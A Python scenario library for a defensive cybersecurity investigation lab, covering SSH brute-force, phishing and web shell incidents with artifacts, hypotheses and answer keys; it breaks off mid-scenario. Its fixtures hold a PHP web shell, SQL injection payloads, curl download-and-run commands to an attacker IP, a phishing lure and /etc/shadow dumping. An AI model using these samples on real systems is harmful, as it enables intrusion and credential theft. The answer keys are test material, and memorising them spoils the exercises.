"""Predefined scenario library for the Cybersecurity Investigation Lab (Phase 9B).

All scenarios and artifacts are entirely fictional, inert, and offline.
Safety banner on every artifact:
[SIMULATION ONLY - INERT FIXTURE - NO HOST EXECUTION]
"""

from __future__ import annotations

from typing import Dict, List, Optional
from .models import (
    EvidenceArtifact,
    HypothesisOption,
    GuidedStep,
    ScenarioAnswerKey,
    InvestigationScenario,
)

SAFETY_WATERMARK = "[SIMULATION ONLY - INERT FIXTURE - NO HOST EXECUTION]\n"


# ==============================================================================
# SCENARIO 1: Suspicious SSH Login Activity
# ==============================================================================
SCENARIO_SSH = InvestigationScenario(
    id="scenario_ssh_brute_force",
    title="Investigation: Suspicious SSH Login & Lateral Access",
    difficulty="beginner",
    estimated_duration_minutes=25,
    category="authentication",
    brief=(
        "The security operations center received an automated alert indicating multiple failed "
        "authentication attempts on the internal Bastion host (192.0.2.10) followed by a successful login "
        "and anomalous shell execution. You must investigate the authentication logs, inspect shell history, "
        "determine whether an account was compromised, identify the attacker's IP and tactics, and recommend hardening actions."
    ),
    learning_objectives=[
        "Distinguish automated brute-force attempts from successful authentications in auth.log",
        "Correlate authentication timestamps with shell command history",
        "Identify Indicators of Compromise (IoCs) including external IP and reconnaissance scripts",
        "Formulate an evidence-grounded containment plan and SSH configuration hardening",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-SSH-01",
            title="Internal Bastion auth.log Extract",
            artifact_type="log",
            source="/var/log/auth.log",
            timestamp_hint="2026-11-14T03:14:00Z - 03:16:30Z",
            description="System authentication log showing external connection attempts to bastion-01.",
            key_indicators=["198.51.100.42", "Failed password for invalid user", "Accepted publickey for deploy"],
            content=(
                f"{SAFETY_WATERMARK}"
                "Nov 14 03:14:02 bastion-01 sshd[28412]: Failed password for invalid user admin from 198.51.100.42 port 49120 ssh2\n"
                "Nov 14 03:14:08 bastion-01 sshd[28415]: Failed password for invalid user root from 198.51.100.42 port 49122 ssh2\n"
                "Nov 14 03:14:15 bastion-01 sshd[28419]: Failed password for invalid user guest from 198.51.100.42 port 49126 ssh2\n"
                "Nov 14 03:14:23 bastion-01 sshd[28424]: Failed password for invalid user test from 198.51.100.42 port 49130 ssh2\n"
                "Nov 14 03:15:40 bastion-01 sshd[28450]: Accepted publickey for deploy from 198.51.100.42 port 49144 ssh2: RSA SHA256:7uK+v9L\n"
                "Nov 14 03:15:40 bastion-01 sshd[28450]: pam_unix(sshd:session): session opened for user deploy by (uid=0)\n"
                "Nov 14 03:16:22 bastion-01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-SSH-02",
            title="Deploy User .bash_history",
            artifact_type="file_content",
            source="/home/deploy/.bash_history",
            timestamp_hint="2026-11-14T03:15:45Z - 03:17:00Z",
            description="Bash history for the 'deploy' account recorded during the active session.",
            key_indicators=["sudo -l", "linpeas.sh", "curl", "198.51.100.42:8000"],
            content=(
                f"{SAFETY_WATERMARK}"
                "id\n"
                "whoami\n"
                "uname -a\n"
                "sudo -l\n"
                "curl -s http://198.51.100.42:8000/linpeas.sh -o /tmp/lp.sh\n"
                "chmod +x /tmp/lp.sh\n"
                "/tmp/lp.sh > /tmp/enum.txt\n"
                "sudo cat /etc/shadow > /tmp/s.out\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-SSH-03",
            title="Bastion SSH Daemon Configuration (/etc/ssh/sshd_config)",
            artifact_type="config",
            source="/etc/ssh/sshd_config",
            timestamp_hint="Current Active Config",
            description="Active OpenSSH daemon configuration on bastion-01.",
            key_indicators=["PermitRootLogin", "PasswordAuthentication", "AllowUsers"],
            content=(
                f"{SAFETY_WATERMARK}"
                "# /etc/ssh/sshd_config extract\n"
                "Port 22\n"
                "PermitRootLogin no\n"
                "PasswordAuthentication yes\n"
                "PubkeyAuthentication yes\n"
                "# AllowUsers not defined - all local users permitted\n"
                "# AllowTcpForwarding yes\n"
                "MaxAuthTries 6\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Compromised credentials/key for 'deploy' used by external adversary (198.51.100.42) to achieve unauthorized access and perform privilege escalation reconnaissance.",
            is_valid_root_cause=True,
            plausibility_rationale="Matches the failed logins from the IP, successful publickey login on deploy, and execution of enumeration scripts.",
            refutation_or_proof="Proven by ART-SSH-01 (failed attempts followed by accepted key from 198.51.100.42) and ART-SSH-02 (linpeas and shadow download).",
            required_evidence_ids=["ART-SSH-01", "ART-SSH-02"],
        ),
        HypothesisOption(
            id="H2",
            statement="Authorized deployment engineer running scheduled automated Ansible maintenance from home.",
            is_valid_root_cause=False,
            plausibility_rationale="The account name is 'deploy' and an SSH key was accepted.",
            refutation_or_proof="Refuted by ART-SSH-01 (preceding brute-force dictionary attempts from the same IP) and ART-SSH-02 (manual execution of linpeas and dumping shadow file).",
            required_evidence_ids=["ART-SSH-01", "ART-SSH-02"],
        ),
        HypothesisOption(
            id="H3",
            statement="External volumetric denial-of-service attack with no breach or unauthorized access achieved.",
            is_valid_root_cause=False,
            plausibility_rationale="There were multiple rapid failed connection attempts.",
            refutation_or_proof="Refuted by ART-SSH-01 line 5: session was opened for user deploy, followed by active privilege enumeration in ART-SSH-02.",
            required_evidence_ids=["ART-SSH-01"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="Initial Triage & Alert Verification",
            prompt="Inspect the provided authentication log (ART-SSH-01). What external IP address initiated the connection, which account was accessed, and was authentication successful?",
            objective="Confirm breach occurrence, adversary source IP, and target username.",
            simplification_levels=[
                "Analogy: Think of auth.log like a front desk visitor register. Look for a stranger knocking on many doors until one unlocks.",
                "Decomposition: Look at lines starting with 'Failed password' to find the IP. Then look for 'Accepted' to see which username let them in.",
                "Minimal: The IP is 198.51.100.42. The compromised account is deploy.",
            ],
            guiding_hints=[
                "Check the IP address listed after 'from' in both failed and accepted lines.",
                "Note the username in 'Accepted publickey for <user>'.",
            ],
            required_evidence_ids=["ART-SSH-01"],
            accepted_findings_keywords=["198.51.100.42", "deploy", "accepted", "publickey", "successful"],
            unsupported_claims_warning=["Claiming database exfiltration or malware encryption without evidence"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Artifact Analysis & Attacker Tactics",
            prompt="Analyze the commands executed in ART-SSH-02. What tools did the attacker download, what were they attempting to accomplish, and what sensitive file did they access via sudo?",
            objective="Identify adversary post-exploitation actions and privilege escalation intent.",
            simplification_levels=[
                "Analogy: After entering the house, the intruder unpacked a lockpick set and opened the safe.",
                "Decomposition: Examine .bash_history line by line: id/whoami (situational awareness), curl linpeas (recon script), sudo cat /etc/shadow (password hashes).",
                "Minimal: Attacker downloaded linpeas.sh from 198.51.100.42:8000 and accessed /etc/shadow using sudo.",
            ],
            guiding_hints=[
                "What script was fetched via curl?",
                "Which command used sudo to read a critical system authentication file?",
            ],
            required_evidence_ids=["ART-SSH-02"],
            accepted_findings_keywords=["linpeas", "enumeration", "privilege escalation", "shadow", "reconnaissance"],
            unsupported_claims_warning=["Claiming ransomware executed or persistent rootkit installed"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Formulation & Evaluation",
            prompt="Select the valid hypothesis (H1, H2, or H3) explaining this incident. Cite specific evidence IDs to prove why your choice is correct and why the alternatives are disproven.",
            objective="Validate the primary root cause hypothesis and refute false theories with evidence.",
            simplification_levels=[
                "Analogy: Compare the suspect's story (legitimate maintenance) with the video footage (reconnaissance script).",
                "Decomposition: H1 is proven by the combination of failed dictionary guesses, key usage, and linpeas execution.",
                "Minimal: H1 is correct. H2 is disproven by linpeas and shadow dumping. H3 is disproven by successful login.",
            ],
            guiding_hints=[
                "Compare H1 with H2: would an automated Ansible run run linpeas and dump /etc/shadow to /tmp?",
                "Cite ART-SSH-01 and ART-SSH-02 directly in your explanation.",
            ],
            required_evidence_ids=["ART-SSH-01", "ART-SSH-02"],
            accepted_findings_keywords=["H1", "compromised", "unauthorized", "refuted", "linpeas"],
            unsupported_claims_warning=["Claiming nation-state attribution without threat intel records"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Immediate Containment Actions",
            prompt="What immediate containment actions must be taken on bastion-01 to stop the active attacker session and prevent further unauthorized access?",
            objective="Develop an emergency containment plan to sever access and revoke compromised keys.",
            simplification_levels=[
                "Analogy: Change the front door locks immediately, kick out the intruder in the living room, and block their phone number.",
                "Decomposition: 1. Terminate deploy session. 2. Revoke deploy SSH authorized_keys. 3. Block IP 198.51.100.42 on firewall.",
                "Minimal: Kill active sessions (pkill -u deploy), revoke authorized_keys, block 198.51.100.42, reset deploy password.",
            ],
            guiding_hints=[
                "Think about active connections: how do you terminate them?",
                "How do you stop the SSH key from being used again?",
            ],
            required_evidence_ids=["ART-SSH-01", "ART-SSH-03"],
            accepted_findings_keywords=["kill", "terminate", "revoke", "authorized_keys", "block", "firewall", "iptables"],
            unsupported_claims_warning=["Reformatting or wiping the machine before preserving volatile RAM and logs"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Defensive Recommendations & Hardening",
            prompt="Based on the configuration weaknesses in ART-SSH-03, what permanent hardening recommendations will prevent this vector in the future?",
            objective="Recommend concrete, industry-standard SSH security hardening.",
            simplification_levels=[
                "Analogy: Install a smart badge reader, allow entry only from authorized office IPs, and limit who can touch the master key.",
                "Decomposition: Disable password auth, enforce AllowUsers/AllowGroups, restrict bastion access to VPN IPs, implement fail2ban/MFA.",
                "Minimal: Restrict SSH to VPN/bastion IPs, enforce MFA/hardware keys, rotate all SSH keys and passwords, review sudoers.",
            ],
            guiding_hints=[
                "Look at PasswordAuthentication and AllowUsers in ART-SSH-03.",
                "What controls prevent brute-force and enforce multi-factor authentication?",
            ],
            required_evidence_ids=["ART-SSH-03"],
            accepted_findings_keywords=["mfa", "allowusers", "passwordauthentication", "rotate", "fail2ban", "vpn", "sudoers"],
            unsupported_claims_warning=["Suggesting disabling SSH completely for administration"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Compromised SSH public key/credentials for user 'deploy' leveraged by external IP 198.51.100.42 following brute-force probing.",
        attack_vector="SSH service on port 22 exposed to external IP without IP allowlist or MFA enforcement.",
        compromised_entities=["bastion-01", "user account 'deploy'", "/etc/shadow credentials"],
        indicators_of_compromise=[
            "198.51.100.42 (Attacker IP)",
            "198.51.100.42:8000/linpeas.sh (Adversary Staging Server)",
            "/tmp/lp.sh and /tmp/enum.txt (Reconnaissance Artifacts)",
            "/tmp/s.out (Exfiltrated Shadow Hash Copy)",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
        critical_evidence_ids=["ART-SSH-01", "ART-SSH-02", "ART-SSH-03"],
        required_containment_actions=[
            "Terminate active attacker SSH sessions (pkill -u deploy)",
            "Block source IP 198.51.100.42 at edge firewall/security groups",
            "Revoke compromised public keys in /home/deploy/.ssh/authorized_keys",
            "Lock the 'deploy' account pending key rotation",
            "Quarantine temporary files in /tmp/ (/tmp/lp.sh, /tmp/enum.txt, /tmp/s.out)",
        ],
        required_defensive_recommendations=[
            "Disable PasswordAuthentication and enforce strict SSH key-based authentication with passphrase",
            "Configure AllowUsers deploy@authorized-ip or restrict SSH port 22 to corporate VPN subnets",
            "Implement Multi-Factor Authentication (MFA/Duo/YubiKey) for Bastion SSH logins",
            "Tighten sudoers to prevent unrestricted 'sudo cat /etc/shadow'",
            "Rotate all system passwords and hashes since /etc/shadow was dumped",
            "Deploy Fail2ban or CrowdSec for rate-limiting failed authentications",
        ],
        unsupported_assumptions=[
            "Adversary deployed kernel rootkit (no evidence)",
            "Adversary exfiltrated SQL database (no evidence of database interaction)",
            "Adversary is a specific nation state (no attribution evidence in local logs)",
        ],
    ),
)


# ==============================================================================
# SCENARIO 2: Phishing Email & Lookalike Domain Credential Harvest
# ==============================================================================
SCENARIO_PHISHING = InvestigationScenario(
    id="scenario_phishing_investigation",
    title="Investigation: Targeted Phishing & Credential Harvest",
    difficulty="beginner",
    estimated_duration_minutes=25,
    category="phishing",
    brief=(
        "An employee in finance reported a suspicious urgent email titled 'URGENT: Corporate Portal Credential Verification'. "
        "Web proxy telemetry indicates that another user clicked the link shortly after delivery. "
        "Investigate the email headers, message body, and proxy access records to determine whether authentication "
        "spoofing occurred, identify the harvesting domain, evaluate credential exposure, and formulate incident remediation."
    ),
    learning_objectives=[
        "Inspect RFC 822 email headers for SPF, DKIM, and Return-Path anomalies",
        "Identify lookalike/homograph domain techniques in hyperlinks",
        "Trace user proxy logs to confirm credential submission",
        "Coordinate mailbox remediation and credential revocation",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-EML-01",
            title="Suspicious Email RFC 822 Headers",
            artifact_type="email_header",
            source="Mail Gateway Exchange Queue / msg_id: 20261114-99812",
            timestamp_hint="2026-11-14T09:10:15Z",
            description="Complete transport headers for the reported message.",
            key_indicators=["Authentication-Results: spf=softfail dkim=none", "From: support@company-portal.internal.attacker-infra.net", "198.51.100.80"],
            content=(
                f"{SAFETY_WATERMARK}"
                "Received: from relay01.attacker-infra.net (relay01.attacker-infra.net [198.51.100.80])\n"
                "    by mailgate.company.internal with ESMTP id 84HF928JSL\n"
                "    for <finance-team@company.internal>; Sat, 14 Nov 2026 09:10:15 +0000\n"
                "Authentication-Results: mailgate.company.internal;\n"
                "    spf=softfail (mailgate.company.internal: domain of bounce@attacker-infra.net does not designate 198.51.100.80 as permitted sender);\n"
                "    dkim=none (no signature found);\n"
                "    dmarc=fail (p=none dis=none) header.from=company.internal\n"
                "From: \"IT Support Helpdesk\" <security-verify@company-portal.security-update.internal.attacker-infra.net>\n"
                "Reply-To: harvesting-collector@attacker-infra.net\n"
                "To: finance-team@company.internal\n"
                "Subject: URGENT: Corporate Portal Credential Verification Within 24 Hours\n"
                "Date: Sat, 14 Nov 2026 09:10:02 +0000\n"
                "Content-Type: text/html; charset=UTF-8\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-EML-02",
            title="Email Message Body & HTML Source",
            artifact_type="file_content",
            source="Mail Gateway Quarantine / msg_id: 20261114-99812",
            timestamp_hint="2026-11-14T09:10:02Z",
            description="Rendered HTML source extract of the delivered phishing message.",
            key_indicators=["href=", "portal.company.internal", "action="],
            content=(
                f"{SAFETY_WATERMARK}"
                "<p>Dear Employee,</p>\n"
                "<p>We have detected irregular sign-in activities on your Single Sign-On (SSO) account. "
                "Failure to verify your identity within 24 hours will result in permanent account suspension.</p>\n"
                "<p><a href=\"http://sso-auth.security-update.internal.attacker-infra.net/login.php?user=finance\">"
                "Click here to verify your corporate credentials (https://portal.company.internal/login)</a></p>\n"
                "<p>Thank you,<br>IT Helpdesk Services</p>\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-EML-03",
            title="Corporate Outbound Web Proxy Log",
            artifact_type="log",
            source="/var/log/squid/access.log",
            timestamp_hint="2026-11-14T09:14:10Z - 09:14:35Z",
            description="Outbound corporate web proxy traffic showing user web interactions.",
            key_indicators=["alice.smith", "POST", "sso-auth.security-update", "302"],
            content=(
                f"{SAFETY_WATERMARK}"
                "2026-11-14 09:14:10 10.0.4.15 alice.smith GET http://sso-auth.security-update.internal.attacker-infra.net/login.php?user=finance 200 4812 Mozilla/5.0\n"
                "2026-11-14 09:14:32 10.0.4.15 alice.smith POST http://sso-auth.security-update.internal.attacker-infra.net/submit.php 302 412 Mozilla/5.0\n"
                "2026-11-14 09:14:35 10.0.4.15 alice.smith GET https://portal.company.internal/index.html 200 12450 Mozilla/5.0\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Targeted credential harvesting campaign using domain spoofing and urgent pretext; user alice.smith submitted credentials on attacker-infra.net.",
            is_valid_root_cause=True,
            plausibility_rationale="Supported by SPF/DKIM failures, deceptive HTML hyperlink, and user's POST request in proxy logs.",
            refutation_or_proof="Proven by ART-EML-01 (SPF softfail / attacker-infra.net), ART-EML-02 (deceptive href), and ART-EML-03 (alice.smith POST to submit.php).",
            required_evidence_ids=["ART-EML-01", "ART-EML-02", "ART-EML-03"],
        ),
        HypothesisOption(
            id="H2",
            statement="Legitimate internal IT department scheduled security password reset notification.",
            is_valid_root_cause=False,
            plausibility_rationale="The display name says 'IT Support Helpdesk' and the anchor text shows company.internal.",
            refutation_or_proof="Refuted by ART-EML-01: relay is 198.51.100.80 (attacker-infra.net), SPF failed, and actual hyperlink points to external domain.",
            required_evidence_ids=["ART-EML-01", "ART-EML-02"],
        ),
        HypothesisOption(
            id="H3",
            statement="Drive-by malware exploit downloading an encrypted ransomware payload onto endpoint 10.0.4.15.",
            is_valid_root_cause=False,
            plausibility_rationale="User clicked a suspicious link from an unknown sender.",
            refutation_or_proof="Refuted by ART-EML-02 and ART-EML-03: there was no executable or file download; the interaction was a credential form submission via POST.",
            required_evidence_ids=["ART-EML-02", "ART-EML-03"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="Header Inspection & Sender Verification",
            prompt="Analyze the email headers in ART-EML-01. What was the originating IP, did SPF and DKIM pass or fail, and what is the real sender domain?",
            objective="Identify technical evidence of email spoofing and transport authentication failure.",
            simplification_levels=[
                "Analogy: Check the postmark on an envelope. The return address says 'Bank', but the postmark says 'Foreign City' with no certified seal.",
                "Decomposition: Look at 'Received: from', 'Authentication-Results', and 'From'. Notice spf=softfail and dkim=none.",
                "Minimal: Originating IP is 198.51.100.80. SPF softfailed, DKIM is missing, real domain is attacker-infra.net.",
            ],
            guiding_hints=[
                "Look at the Authentication-Results line.",
                "Compare the From display text with the actual domain in the brackets and the Received relay.",
            ],
            required_evidence_ids=["ART-EML-01"],
            accepted_findings_keywords=["198.51.100.80", "spf", "dkim", "softfail", "fail", "attacker-infra.net"],
            unsupported_claims_warning=["Claiming email was encrypted with PGP without evidence"],
        ),
        GuidedStep(
            step_id="evidence_analysis",
            order=2,
            title="Link Deception & User Interaction",
            prompt="Examine the HTML source in ART-EML-02 and the proxy log in ART-EML-03. How did the email deceive the recipient, which user interacted with it, and what action did that user perform?",
            objective="Detect deceptive hyperlink mismatch and verify user credential submission.",
            simplification_levels=[
                "Analogy: The sign on the road said 'Highway Entrance', but the road actually led into an abandoned warehouse.",
                "Decomposition: The text shown to the user is company.internal, but the href attribute points to attacker-infra.net. In ART-EML-03, alice.smith sent a POST request.",
                "Minimal: Link text disguised destination. Alice Smith clicked and submitted credentials via POST at 09:14:32.",
            ],
            guiding_hints=[
                "Compare the text inside `<a href='...'>` with the URL in `href=`.",
                "Check ART-EML-03 for a POST request and identify the username.",
            ],
            required_evidence_ids=["ART-EML-02", "ART-EML-03"],
            accepted_findings_keywords=["href", "disguised", "deceptive", "alice.smith", "post", "submitted", "credentials"],
            unsupported_claims_warning=["Claiming malware infected the endpoint when only web POST occurred"],
        ),
        GuidedStep(
            step_id="hypothesis_eval",
            order=3,
            title="Hypothesis Selection & Validation",
            prompt="Which hypothesis (H1, H2, or H3) explains this incident? Cite specific evidence IDs showing credential harvesting and refuting the other hypotheses.",
            objective="Select valid hypothesis and cite evidence refuting benign or malware theories.",
            simplification_levels=[
                "Analogy: H1 is the fake website trap. H2 is assuming it was real IT. H3 is assuming a bomb instead of a trick.",
                "Decomposition: H1 is verified by the spoofed headers (ART-EML-01), deceptive link (ART-EML-02), and form submission (ART-EML-03).",
                "Minimal: H1 is correct. H2 is disproven by SPF failure and external relay. H3 is disproven by lack of payload download.",
            ],
            guiding_hints=["Cite ART-EML-01, ART-EML-02, and ART-EML-03 to support H1."],
            required_evidence_ids=["ART-EML-01", "ART-EML-02", "ART-EML-03"],
            accepted_findings_keywords=["H1", "credential", "harvest", "spoofed", "refuted"],
            unsupported_claims_warning=["Asserting the user was part of an insider threat conspiracy"],
        ),
        GuidedStep(
            step_id="containment",
            order=4,
            title="Incident Containment Actions",
            prompt="What immediate containment actions must be executed for user alice.smith and the rest of the organization?",
            objective="Prevent unauthorized credential use and purge phishing artifacts.",
            simplification_levels=[
                "Analogy: Reset Alice's office keys and alarm code right now, and recall the fake letters from everyone else's mailboxes.",
                "Decomposition: 1. Force password reset & revoke sessions for alice.smith. 2. Block domain & IP on proxy/firewall. 3. Purge email from all mailboxes.",
                "Minimal: Revoke active sessions for alice.smith, reset password, block attacker-infra.net domain/IP, search and purge email.",
            ],
            guiding_hints=[
                "What needs to happen to Alice's SSO account and active sessions?",
                "What needs to happen to the email sitting in other employees' inboxes?",
            ],
            required_evidence_ids=["ART-EML-01", "ART-EML-03"],
            accepted_findings_keywords=["reset", "password", "revoke", "sessions", "purge", "block", "domain", "firewall"],
            unsupported_claims_warning=["Wiping Alice's computer hard drive for a credential phishing submission"],
        ),
        GuidedStep(
            step_id="recommendations",
            order=5,
            title="Strategic Defensive Improvements",
            prompt="What technical email and authentication controls should the organization implement to prevent future spoofing and credential theft?",
            objective="Formulate technical defenses: DMARC enforcement, MFA with FIDO2/WebAuthn, and email filtering.",
            simplification_levels=[
                "Analogy: Put a tamper-proof seal on all legitimate mail and require fingerprint verification to open doors.",
                "Decomposition: 1. Set DMARC policy to p=reject. 2. Require FIDO2/WebAuthn phishing-resistant MFA. 3. URL rewriting/inspection gateway.",
                "Minimal: Enforce DMARC reject policy, implement FIDO2/WebAuthn phishing-resistant MFA, deploy email gateway link protection.",
            ],
            guiding_hints=[
                "Look at the DMARC line in ART-EML-01: what is p=none vs p=reject?",
                "What type of MFA cannot be stolen by a proxy credential harvester?",
            ],
            required_evidence_ids=["ART-EML-01"],
            accepted_findings_keywords=["dmarc", "reject", "fido2", "webauthn", "mfa", "phishing-resistant", "spf", "dkim"],
            unsupported_claims_warning=["Relying solely on user awareness training without technical controls"],
        ),
    ],
    answer_key=ScenarioAnswerKey(
        primary_root_cause="Targeted credential harvesting phishing email with spoofed sender and deceptive link successfully tricked employee alice.smith into submitting corporate credentials.",
        attack_vector="Inbound SMTP email lacking DMARC enforcement; lookalike domain and external HTTP credential harvest page.",
        compromised_entities=["alice.smith corporate account credentials", "finance-team targeted mailboxes"],
        indicators_of_compromise=[
            "198.51.100.80 (Attacker Mail Relay)",
            "attacker-infra.net (Adversary Domain Infrastructure)",
            "sso-auth.security-update.internal.attacker-infra.net (Credential Harvester Host)",
            "http://sso-auth.security-update.internal.attacker-infra.net/submit.php (Capture Endpoint)",
        ],
        correct_hypotheses=["H1"],
        invalid_hypotheses=["H2", "H3"],
        critical_evidence_ids=["ART-EML-01", "ART-EML-02", "ART-EML-03"],
        required_containment_actions=[
            "Immediately revoke all active SSO and VPN sessions for alice.smith",
            "Perform immediate password reset on alice.smith account",
            "Block IP 198.51.100.80 and domain *.attacker-infra.net on perimeter firewall and web proxy",
            "Search and purge the malicious email across all corporate mailboxes via Exchange/M365 compliance search",
        ],
        required_defensive_recommendations=[
            "Upgrade DMARC record from p=none to p=reject or p=quarantine to block spoofed domain emails",
            "Enforce phishing-resistant Multi-Factor Authentication (FIDO2 / WebAuthn security keys)",
            "Deploy secure email gateway with automated domain reputation, SPF/DKIM verification, and link rewriting",
            "Implement endpoint and browser protective DNS filtering (RPZ / Umbrella) to block newly observed domains",
        ],
        unsupported_assumptions=[
            "Attacker installed ransomware on the finance workstation (no evidence in proxy or body)",
            "Attacker exfiltrated database files over SSH (no evidence)",
            "The employee intentionally aided the attacker (unsupported accusation)",
        ],
    ),
)


# ==============================================================================
# SCENARIO 3: Web Server Access-Log Anomalies & Web Shell Upload
# ==============================================================================
SCENARIO_WEB = InvestigationScenario(
    id="scenario_web_access_log",
    title="Investigation: Web Server SQLi Probing & Web Shell Upload",
    difficulty="intermediate",
    estimated_duration_minutes=30,
    category="web_security",
    brief=(
        "Web server performance monitoring detected sudden unusual CPU activity and unauthorized outbound connections "
        "from the production Apache/Nginx web server (10.0.2.25). Investigate access logs, error logs, and the upload directory "
        "to reconstruct the attacker's path, determine whether arbitrary code execution occurred, identify the web shell artifact, "
        "and establish containment and remediation."
    ),
    learning_objectives=[
        "Trace HTTP attack patterns in web server access logs (reconnaissance, probing, exploitation)",
        "Differentiate failed vulnerability probes (500/404) from successful uploads and execution (200 OK)",
        "Inspect inert PHP web shell code for arbitrary command execution functionality",
        "Formulate web application containment and web server execution hardening",
    ],
    artifacts=[
        EvidenceArtifact(
            id="ART-WEB-01",
            title="Nginx Access Log (/var/log/nginx/access.log)",
            artifact_type="log",
            source="/var/log/nginx/access.log",
            timestamp_hint="2026-11-14T05:20:10Z - 05:24:45Z",
            description="Production web server HTTP request access log extract.",
            key_indicators=["198.51.100.77", "UNION SELECT", "upload_avatar.php", "cmd.php?cmd="],
            content=(
                f"{SAFETY_WATERMARK}"
                "198.51.100.77 - - [14/Nov/2026:05:20:11 +0000] \"GET /catalog.php?id=1%27%20OR%201=1-- HTTP/1.1\" 500 248 \"-\" \"sqlmap/1.7#dev\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:20:14 +0000] \"GET /catalog.php?id=1%27%20UNION%20SELECT%20null,version()-- HTTP/1.1\" 500 248 \"-\" \"sqlmap/1.7#dev\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:21:40 +0000] \"GET /admin/login.php HTTP/1.1\" 200 3120 \"-\" \"Mozilla/5.0\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:22:15 +0000] \"POST /admin/upload_avatar.php HTTP/1.1\" 200 450 \"http://site.internal/admin/upload_avatar.php\" \"Mozilla/5.0\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:23:01 +0000] \"GET /uploads/avatars/cmd.php?cmd=whoami HTTP/1.1\" 200 18 \"-\" \"Mozilla/5.0\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:23:18 +0000] \"GET /uploads/avatars/cmd.php?cmd=cat+%2Fetc%2Fpasswd HTTP/1.1\" 200 1840 \"-\" \"Mozilla/5.0\"\n"
                "198.51.100.77 - - [14/Nov/2026:05:24:02 +0000] \"GET /uploads/avatars/cmd.php?cmd=curl+http%3A%2F%2F198.51.100.77%3A9001%2Fagent+-o+%2Ftmp%2Fagent HTTP/1.1\" 200 0 \"-\" \"Mozilla/5.0\"\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-WEB-02",
            title="Uploaded File Content (/var/www/html/uploads/avatars/cmd.php)",
            artifact_type="file_content",
            source="/var/www/html/uploads/avatars/cmd.php",
            timestamp_hint="File creation: 2026-11-14T05:22:15Z",
            description="Content of the file uploaded to the public avatar directory.",
            key_indicators=["system($_GET['cmd'])", "cmd.php", "web shell"],
            content=(
                f"{SAFETY_WATERMARK}"
                "<?php\n"
                "// Inert simulation fixture\n"
                "if (isset($_GET['cmd'])) {\n"
                "    echo \"<pre>\";\n"
                "    system($_GET['cmd']);\n"
                "    echo \"</pre>\";\n"
                "}\n"
                "?>\n"
            ),
        ),
        EvidenceArtifact(
            id="ART-WEB-03",
            title="Nginx VirtualHost Configuration Extract",
            artifact_type="config",
            source="/etc/nginx/sites-available/default",
            timestamp_hint="Current Active Config",
            description="Web server configuration controlling PHP execution and uploads directory.",
            key_indicators=[r"location ~ \.php$", "fastcgi_pass", "location /uploads"],
            content=(
                f"{SAFETY_WATERMARK}"
                "server {\n"
                "    listen 80;\n"
                "    root /var/www/html;\n"
                "    index index.php index.html;\n\n"
                "    # Global PHP execution handler\n"
                "    location ~ \\.php$ {\n"
                "        include snippets/fastcgi-php.conf;\n"
                "        fastcgi_pass unix:/var/run/php/php8.2-fpm.sock;\n"
                "    }\n\n"
                "    # Uploads directory - MISSING execution denial\n"
                "    location /uploads/ {\n"
                "        autoindex off;\n"
                "        # Notice: php files are allowed to be executed here!\n"
                "    }\n"
                "}\n"
            ),
        ),
    ],
    hypotheses=[
        HypothesisOption(
            id="H1",
            statement="Adversary tested SQLi, bypassed upload controls in upload_avatar.php, uploaded web shell cmd.php, and executed OS commands as www-data.",
            is_valid_root_cause=True,
            plausibility_rationale="Log clearly shows upload of cmd.php followed by GET requests with OS commands returning HTTP 200.",
            refutation_or_proof="Proven by ART-WEB-01 (upload and cmd execution lines), ART-WEB-02 (web shell PHP code), and ART-WEB-03 (lack of PHP disablement in /uploads/).",
            required_evidence_ids=["ART-WEB-01", "ART-WEB-02", "ART-WEB-03"],
        ),
        HypothesisOption(
            id="H2",
            statement="Database breach via SQL Injection successfully extracted administrator credentials and customer tables.",
            is_valid_root_cause=False,
            plausibility_rationale="The log begins with SQL injection signatures like UNION SELECT and sqlmap user agent.",
            refutation_or_proof="Refuted by ART-WEB-01: lines 1 and 2 returned HTTP 500 server error (failed injection). The compromise occurred later via file upload and web shell.",
            required_evidence_ids=["ART-WEB-01"],
        ),
        HypothesisOption(
            id="H3",
            statement="Volumetric HTTP flood / DDoS attack aimed at exhausting web server bandwidth.",
            is_valid_root_cause=False,
            plausibility_rationale="There were several rapid requests in the log.",
            refutation_or_proof="Refuted by ART-WEB-01: low request volume with specific high-impact payloads (upload and command execution), not bandwidth exhaustion.",
            required_evidence_ids=["ART-WEB-01"],
        ),
    ],
    guided_steps=[
        GuidedStep(
            step_id="triage",
            order=1,
            title="Log Triage & Attack Vector Identification",
            prompt="Inspect ART-WEB-01. What did the attacker initially attempt, did that initial attempt succeed, and what endpoint did they use next?",
            objective="Distinguish failed SQLi reconnaissance from the subsequent file upload attack.",
            simplification_levels=[
                "Analogy: The burglar jiggled the window lock (failed with error 500), then walked around to the side door (upload form) which opened.",
                "Decomposition: Look at HTTP status codes: 500 means server error/failed query. Then notice 200 OK on POST /admin/upload_avatar.php.",
                "Minimal: Initial SQLi failed (HTTP 500). Attacker switched to /admin/upload_avatar.php which succeeded (HTTP 200).",
            ],
            guiding_hints=[
                "Look at the response codes for the first two requests versus the fourth request.",
            ],
            required_evidence_ids=["ART-WEB-01"],
